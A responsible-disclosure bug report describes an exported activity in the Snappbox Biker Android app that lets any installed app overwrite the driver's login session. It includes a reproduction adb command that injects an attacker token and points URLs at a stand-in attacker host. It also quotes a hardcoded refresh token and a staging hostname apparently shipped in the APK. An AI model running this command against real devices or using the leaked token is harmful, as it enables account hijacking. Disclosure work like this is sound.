# Exported activity lets any app overwrite the driver's login session (Snappbox Biker Android app)

**Reporter:** Matthew Truth
**Date:** 2026-12-14
**Asset:** Snappbox Biker Android app, package `com.snappbox.bikerapp`. The session is used against the in-scope biker API `api.snapp.site`.
**Class:** Authorization flaw / session integrity (exported component with no caller check)
**Severity (self-assessed):** Medium (CVSS:3.1 AV:L/AC:L/PR:N/UI:N/S:U/C:L/I:H/A:L)

## Summary
`com.snappbox.support.SupportActivity` is exported (`android:exported="true"`) with no permission and no caller check. On launch it reads six values from the Intent extras and writes them straight into the app's persistent `AppPreferences`, including the session `token`, `refreshToken`, `bikerId`, and `contentUrl`.

So any app on the driver's phone, with no permissions, can overwrite the stored login session. It can set the session to an attacker's own token (session fixation), so the driver keeps working but inside the attacker's account, or it can corrupt the session and point the support WebView at an attacker's URL.

## Affected component
Manifest:
```xml
<activity android:name="com.snappbox.support.SupportActivity"
          android:exported="true"
          android:screenOrientation="portrait"
          android:windowSoftInputMode="adjustResize"/>
```
No `android:permission`, no signature guard, no intent-filter restriction.

Decompiled launch method: each extra is written into persistent preferences.
```
token        = getIntent().getStringExtra("token")        -> setToken(...)
refreshToken = getIntent().getStringExtra("refreshToken") -> setRefreshToken(...)
baseUrl      = getIntent().getStringExtra("baseUrl")      -> setSupportBaseUrl(...)
contentUrl   = getIntent().getStringExtra("contentUrl")   -> setContentUrl(...)
refreshUrl   = getIntent().getStringExtra("refreshUrl")   -> setRefreshTokenUrl(...)
bikerId      = getIntent().getStringExtra("bikerId")      -> setBikerId(...)
```
Nothing checks that the caller is the app itself.

## Steps to reproduce
From any app on a device with the biker app installed (shown here with `adb`, but any app can call `startActivity` with the same Intent):
```bash
adb shell am start \
  -n com.snappbox.bikerapp/com.snappbox.support.SupportActivity \
  --es token "ATTACKER_TOKEN" \
  --es refreshToken "ATTACKER_REFRESH" \
  --es bikerId "9999999" \
  --es contentUrl "https://attacker.example/" \
  --es baseUrl "https://attacker.example/"
```
The launch method runs and overwrites the stored `token`, `refreshToken`, `bikerId`, and `contentUrl` with the caller's values, with no user interaction.

This replaces the stored session, so I confirmed it by reading the decompiled method on my own device rather than overwriting a live session. No real user's data was accessed.

## Impact
- Session fixation: an app sets the driver's `token`/`refreshToken` to the attacker's session, and the driver's work, including any uploaded documents, lands in the attacker's account.
- Session tampering: the attacker can instead corrupt the session or point `contentUrl`/`baseUrl`/`refreshUrl` at their own server, which the support flow then uses.
- No permissions, no user interaction, no root. It needs only one malicious app installed.

## Secondary issue: hardcoded credentials in the client
The same method ships with hardcoded fallback values in the APK: a default session JWT (`alg: HS512`, `bid: 3225278`, `ROLE_BIKER`, `exp` January 2025, so likely expired), `refreshToken = "Ea4ECBnZKY4J1J8kMqJKLS5wjm0H0uEI6ytwDQ1A"`, `bikerId = "3225278"`, and a staging URL `biker-box-staging-101.apps.private.okd4.teh-1.snappcloud.io`. If that refresh token still works, it is a credential leak in the shipped app. I did not test whether it is live, since that could touch another account's session. Please check and rotate it internally.

## Suggested fix
- Set `android:exported="false"` on `SupportActivity`, or guard it with a signature-level permission.
- Do not take session material (`token`, `refreshToken`, `bikerId`) from Intent extras. Read the session only from the app's own storage.
- Remove the hardcoded token and refresh token from the client, and rotate the leaked one if it still works.

## Notes
Local vector: it needs a malicious app already on the device. Reported as an authorization issue, not social engineering or clickjacking. Tested on a Samsung Galaxy S24, own device, own account, no real user data. The asset is the app client; its session is used against the in-scope `api.snapp.site`. If you scope the mobile client out, let me know and disregard.
